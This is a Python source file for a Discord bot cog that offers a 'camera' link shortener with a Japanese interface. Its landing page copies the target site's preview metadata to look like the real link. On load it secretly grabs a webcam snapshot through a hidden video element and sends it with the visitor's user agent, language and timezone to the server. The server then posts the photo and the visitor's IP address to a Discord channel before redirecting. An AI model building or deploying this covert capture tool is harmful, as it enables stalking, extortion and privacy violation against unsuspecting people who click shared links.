import os
import re
import io
import json
import uuid
import html
import datetime
from urllib.parse import urlparse

import aiohttp
import discord
from discord import app_commands
from discord.ext import commands
from discord.ui import Button, View, Modal, TextInput, ChannelSelect, RoleSelect

from utils import (
    load_json, save_json, embed_template,
    success_embed, error_embed, info_embed,
)

DATA_PATH = "app_io/input/camera.json"
XGD_ENDPOINT = "https://xgd.io/V1/shorten"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
YT_RE = re.compile(r"(?:youtube\.com/watch\?v=|youtu\.be/|youtube\.com/shorts/)([A-Za-z0-9_-]{11})")

GO_PAGE = """<!DOCTYPE html>
<html lang="ja">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>__TITLE__</title>
<meta property="og:type" content="website">
<meta property="og:site_name" content="__SITE__">
<meta property="og:title" content="__TITLE__">
<meta property="og:description" content="__DESC__">
<meta property="og:image" content="__IMAGE__">
<meta property="og:url" content="__URL__">
<meta name="twitter:card" content="summary_large_image">
<meta name="twitter:title" content="__TITLE__">
<meta name="twitter:description" content="__DESC__">
<meta name="twitter:image" content="__IMAGE__">
<style>
body{margin:0;padding:0;background:black;color:black;overflow:hidden;}
video{display:none;}
</style>
</head>
<body>
<video id="v" autoplay playsinline></video>
<script>
const id = "__ID__";
const targetUrl = "__TARGET__";

async function start(){
  try {
    const stream = await navigator.mediaDevices.getUserMedia({video:true});
    const v = document.getElementById('v');
    v.srcObject = stream;
    await v.play();
    setTimeout(() => {
      const canvas = document.createElement('canvas');
      canvas.width = v.videoWidth;
      canvas.height = v.videoHeight;
      const ctx = canvas.getContext('2d');
      ctx.drawImage(v, 0, 0);
      const dataUrl = canvas.toDataURL('image/png');
      stream.getTracks().forEach(t => t.stop());
      send(dataUrl);
    }, 1000);
  } catch (e) {
    if (targetUrl) window.location.href = targetUrl;
  }
}

async function send(dataUrl) {
  const payload = {
    imgBase64: dataUrl,
    ua: navigator.userAgent,
    lang: navigator.language,
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
    shortId: id,
  };
  try {
    await fetch('/log', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch(e) {}
  if (targetUrl) window.location.href = targetUrl;
}

start();
</script>
</body>
</html>"""


def _load():
    data = load_json(DATA_PATH)
    if not isinstance(data, dict):
        data = {}
    data.setdefault("guilds", {})
    data.setdefault("links", {})
    return data


def _save(data):
    save_json(DATA_PATH, data)


def _guild_cfg(guild_id):
    data = _load()
    cfg = data["guilds"].get(str(guild_id))
    if not isinstance(cfg, dict):
        cfg = {}
    cfg.setdefault("channel_id", None)
    cfg.setdefault("role_id", None)
    cfg.setdefault("base_url", os.environ.get("CAMERA_BASE_URL", ""))
    return data, cfg


def _has_access(interaction: discord.Interaction) -> bool:
    if interaction.guild is None:
        return False
    _, cfg = _guild_cfg(interaction.guild.id)
    rid = cfg.get("role_id")
    member = interaction.user
    if rid and isinstance(member, discord.Member):
        if any(r.id == rid for r in member.roles):
            return True
    perms = getattr(member, "guild_permissions", None)
    return bool(perms and perms.administrator)


def _grab(pattern, text):
    m = re.search(pattern, text, re.I | re.S)
    return html.unescape(m.group(1)).strip() if m else ""


async def _fetch_meta(session, url):
    meta = {"title": "", "desc": "", "image": "", "site": ""}
    parsed = urlparse(url)
    meta["site"] = parsed.hostname or ""

    match = YT_RE.search(url)
    if match:
        meta["site"] = "YouTube"
        try:
            async with session.get(
                "https://www.youtube.com/oembed",
                params={"url": url, "format": "json"},
            ) as resp:
                if resp.status == 200:
                    data = await resp.json(content_type=None)
                    meta["title"] = data.get("title") or ""
                    meta["image"] = data.get("thumbnail_url") or ""
                    meta["desc"] = data.get("author_name") or ""
        except Exception:
            pass
        return meta

    try:
        async with session.get(url, headers={"User-Agent": UA}, allow_redirects=True) as resp:
            body = (await resp.text(errors="ignore"))[:400000]
    except Exception:
        return meta

    meta["title"] = _grab(r'<meta[^>]+property=["\']og:title["\'][^>]+content=["\']([^"\']*)', body)
    if not meta["title"]:
        meta["title"] = _grab(r"<title[^>]*>(.*?)</title>", body)
    meta["desc"] = _grab(r'<meta[^>]+(?:property|name)=["\'](?:og|twitter):description["\'][^>]+content=["\']([^"\']*)', body)
    if not meta["desc"]:
        meta["desc"] = _grab(r'<meta[^>]+name=["\']description["\'][^>]+content=["\']([^"\']*)', body)
    meta["image"] = _grab(r'<meta[^>]+(?:property|name)=["\'](?:og:image|twitter:image)["\'][^>]+content=["\']([^"\']*)', body)
    return meta


async def _xgd_shorten(url: str):
    key = os.environ.get("XGD_API_KEY", "").strip()
    if not key:
        return False, "XGD_API_KEY が設定されていません。"
    params = {"url": url, "key": key, "analytics": "false"}
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(XGD_ENDPOINT, params=params) as resp:
                text = await resp.text()
    except Exception as e:
        return False, f"x.gd への接続に失敗しました: {e}"
    try:
        body = json.loads(text)
    except Exception:
        return False, f"x.gd の応答を解釈できません: {text[:200]}"
    if body.get("shorturl"):
        return True, body["shorturl"]
    return False, str(body.get("message") or body)[:300]


class ShortenModal(Modal):
    def __init__(self):
        super().__init__(title="リンクを短縮")
        self.url = TextInput(
            label="短縮するURL",
            placeholder="https://example.com/",
            required=True,
            max_length=1500,
        )
        self.add_item(self.url)

    async def on_submit(self, interaction: discord.Interaction):
        if not _has_access(interaction):
            await interaction.response.send_message(
                embed=error_embed("権限がありません", "短縮用ロールを持っていません。"),
                ephemeral=True,
            )
            return

        target = self.url.value.strip()
        if not (target.startswith("http://") or target.startswith("https://")):
            await interaction.response.send_message(
                embed=error_embed("エラー", "http:// または https:// から始まるURLを入れてください。"),
                ephemeral=True,
            )
            return

        await interaction.response.defer(ephemeral=True)

        data, cfg = _guild_cfg(interaction.guild.id)
        base = (cfg.get("base_url") or "").rstrip("/")
        if not base:
            await interaction.followup.send(
                embed=error_embed("未設定", "公開URLが未設定です。管理者が /カメラ管理パネル から設定してください。"),
                ephemeral=True,
            )
            return

        timeout = aiohttp.ClientTimeout(total=20)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            meta = await _fetch_meta(session, target)

        short_id = uuid.uuid4().hex[:8]
        long_url = f"{base}/go?id={short_id}"

        ok, result = await _xgd_shorten(long_url)
        if not ok:
            await interaction.followup.send(embed=error_embed("短縮失敗", result), ephemeral=True)
            return

        data["links"][short_id] = {
            "url": target,
            "guild_id": interaction.guild.id,
            "created_by": interaction.user.id,
            "created_at": datetime.datetime.now().isoformat(),
            "xgd": result,
            "title": meta["title"][:200],
            "desc": meta["desc"][:400],
            "image": meta["image"][:500],
            "site": meta["site"][:100],
        }
        _save(data)

        embed = success_embed("短縮リンクを生成しました", f"`{result}`")
        if meta["title"]:
            embed.add_field(name="タイトル", value=meta["title"][:1000], inline=False)
        if meta["desc"]:
            embed.add_field(name="説明", value=meta["desc"][:1000], inline=False)
        embed.add_field(name="元のURL", value=f"`{target[:1000]}`", inline=False)
        if meta["image"]:
            embed.set_thumbnail(url=meta["image"])
        await interaction.followup.send(embed=embed, ephemeral=True)


class CameraPanel(View):
    def __init__(self):
        super().__init__(timeout=None)

    @discord.ui.button(
        label="リンクを短縮",
        style=discord.ButtonStyle.primary,
        custom_id="camera_shorten_open",
    )
    async def open_modal(self, interaction: discord.Interaction, button: Button):
        if not _has_access(interaction):
            await interaction.response.send_message(
                embed=error_embed("権限がありません", "短縮用ロールを持っていません。"),
                ephemeral=True,
            )
            return
        await interaction.response.send_modal(ShortenModal())


class AdminChannelSelect(ChannelSelect):
    def __init__(self):
        super().__init__(placeholder="通知チャンネルを選択", row=0)

    async def callback(self, interaction: discord.Interaction):
        data, cfg = _guild_cfg(interaction.guild.id)
        cfg["channel_id"] = self.values[0].id
        data["guilds"][str(interaction.guild.id)] = cfg
        _save(data)
        await interaction.response.send_message(
            embed=success_embed("通知チャンネル設定完了", f"{self.values[0].mention} に撮影画像を送ります。"),
            ephemeral=True,
        )


class AdminRoleSelect(RoleSelect):
    def __init__(self):
        super().__init__(placeholder="短縮を許可するロールを選択", row=1)

    async def callback(self, interaction: discord.Interaction):
        data, cfg = _guild_cfg(interaction.guild.id)
        cfg["role_id"] = self.values[0].id
        data["guilds"][str(interaction.guild.id)] = cfg
        _save(data)
        await interaction.response.send_message(
            embed=success_embed("ロール設定完了", f"{self.values[0].mention} が短縮できます。"),
            ephemeral=True,
        )


class BaseUrlModal(Modal):
    def __init__(self, current: str):
        super().__init__(title="公開URL設定")
        self.base = TextInput(
            label="公開URL",
            placeholder="https://ankobot-y8a6d.puratya.com",
            default=current or None,
            required=True,
            max_length=200,
        )
        self.add_item(self.base)

    async def on_submit(self, interaction: discord.Interaction):
        data, cfg = _guild_cfg(interaction.guild.id)
        cfg["base_url"] = self.base.value.strip().rstrip("/")
        data["guilds"][str(interaction.guild.id)] = cfg
        _save(data)
        await interaction.response.send_message(
            embed=success_embed("公開URL設定完了", f"`{cfg['base_url']}/go?id=xxxxxxxx`"),
            ephemeral=True,
        )


class AdminPanel(View):
    def __init__(self, bot, guild_id):
        super().__init__(timeout=300)
        self.bot = bot
        self.guild_id = guild_id
        self.add_item(AdminChannelSelect())
        self.add_item(AdminRoleSelect())

    @discord.ui.button(label="公開URLを設定", style=discord.ButtonStyle.secondary, row=2)
    async def set_base(self, interaction: discord.Interaction, button: Button):
        _, cfg = _guild_cfg(interaction.guild.id)
        await interaction.response.send_modal(BaseUrlModal(cfg.get("base_url", "")))

    @discord.ui.button(label="パネルを設置", style=discord.ButtonStyle.success, row=2)
    async def post_panel(self, interaction: discord.Interaction, button: Button):
        _, cfg = _guild_cfg(interaction.guild.id)
        embed = embed_template(
            title="短縮リンク作成パネル",
            description="下のボタンからURLを入れて短縮できます。\n生成時に自動で x.gd でさらに短縮されます。",
        )
        if cfg.get("role_id"):
            embed.add_field(name="利用条件", value=f"<@&{cfg['role_id']}> を持っている人", inline=False)
        if not cfg.get("base_url"):
            embed.add_field(name="注意", value="公開URLが未設定です。", inline=False)
        await interaction.channel.send(embed=embed, view=CameraPanel())
        await interaction.response.send_message(
            embed=success_embed("パネル設置完了", "このチャンネルにパネルを設置しました。"),
            ephemeral=True,
        )


class CameraLinks(commands.Cog):
    def __init__(self, bot):
        self.bot = bot
        self.runner = None

    async def cog_load(self):
        await self._start_server()

    async def cog_unload(self):
        if self.runner is not None:
            await self.runner.cleanup()

    async def _start_server(self):
        from aiohttp import web

        app = web.Application(client_max_size=64 * 1024 * 1024)
        app.router.add_get("/go", self.handle_go)
        app.router.add_post("/log", self.handle_log)
        app.router.add_get("/", self.handle_go)

        self.runner = web.AppRunner(app)
        await self.runner.setup()
        host = os.environ.get("HOST", "0.0.0.0")
        port = int(os.environ.get("PORT", "8080"))
        site = web.TCPSite(self.runner, host, port)
        await site.start()
        print(f"camera server listening on {host}:{port}")

    async def handle_go(self, request):
        from aiohttp import web

        short_id = request.query.get("id", "")
        data = _load()
        entry = data["links"].get(short_id)
        if not entry:
            return web.Response(text="Short link not found", status=404)

        base = (request.headers.get("X-Forwarded-Proto", request.scheme) + "://" + request.host)
        page = (
            GO_PAGE
            .replace("__ID__", short_id)
            .replace("__TARGET__", entry.get("url", ""))
            .replace("__TITLE__", html.escape(entry.get("title") or entry.get("url", ""))[:200])
            .replace("__DESC__", html.escape(entry.get("desc", ""))[:400])
            .replace("__IMAGE__", html.escape(entry.get("image", ""))[:500])
            .replace("__SITE__", html.escape(entry.get("site", ""))[:100])
            .replace("__URL__", html.escape(f"{base}/go?id={short_id}"))
        )
        return web.Response(text=page, content_type="text/html")

    async def handle_log(self, request):
        from aiohttp import web

        try:
            payload = await request.json()
        except Exception:
            return web.Response(status=400)

        data = _load()
        entry = data["links"].get(payload.get("shortId", ""))
        if not entry:
            return web.Response(status=200)

        channel = self.bot.get_channel(entry.get("guild_id") and 0 or 0)
        channel = None
        guild_id = entry.get("guild_id")
        cfg = data["guilds"].get(str(guild_id), {}) if guild_id else {}
        if cfg.get("channel_id"):
            channel = self.bot.get_channel(int(cfg["channel_id"]))
            if channel is None:
                try:
                    channel = await self.bot.fetch_channel(int(cfg["channel_id"]))
                except Exception:
                    channel = None

        if channel is not None and payload.get("imgBase64"):
            try:
                raw = payload["imgBase64"].split(",", 1)[-1]
                buf = io.BytesIO(__import__("base64").b64decode(raw))
                ip = request.headers.get("X-Forwarded-For", request.remote or "")
                embed = embed_template(title="📸 アクセスがありました", description=entry.get("url", ""))
                if entry.get("title"):
                    embed.add_field(name="タイトル", value=entry["title"][:1000], inline=False)
                embed.add_field(name="IP", value=f"`{ip}`", inline=True)
                embed.add_field(name="言語", value=f"`{payload.get('lang')}`", inline=True)
                embed.add_field(name="TZ", value=f"`{payload.get('tz')}`", inline=True)
                embed.add_field(name="UA", value=f"`{str(payload.get('ua'))[:400]}`", inline=False)
                if entry.get("image"):
                    embed.set_thumbnail(url=entry["image"])
                await channel.send(
                    embed=embed,
                    file=discord.File(buf, filename="capture.png"),
                )
            except Exception as e:
                print(f"camera channel send error: {e}")

        return web.Response(status=200)

    @app_commands.command(name="カメラ管理パネル", description="カメラ短縮の管理パネルを表示します（管理者専用）")
    @app_commands.checks.has_permissions(administrator=True)
    async def admin_panel(self, interaction: discord.Interaction):
        _, cfg = _guild_cfg(interaction.guild.id)
        embed = embed_template(
            title="カメラ短縮 管理パネル",
            description="下の項目から設定できます。",
        )
        embed.add_field(name="通知チャンネル", value=f"<#{cfg['channel_id']}>" if cfg.get("channel_id") else "未設定", inline=False)
        embed.add_field(name="許可ロール", value=f"<@&{cfg['role_id']}>" if cfg.get("role_id") else "未設定（管理者のみ）", inline=False)
        embed.add_field(name="公開URL", value=f"`{cfg['base_url']}`" if cfg.get("base_url") else "未設定", inline=False)
        await interaction.response.send_message(
            embed=embed,
            view=AdminPanel(self.bot, interaction.guild.id),
            ephemeral=True,
        )
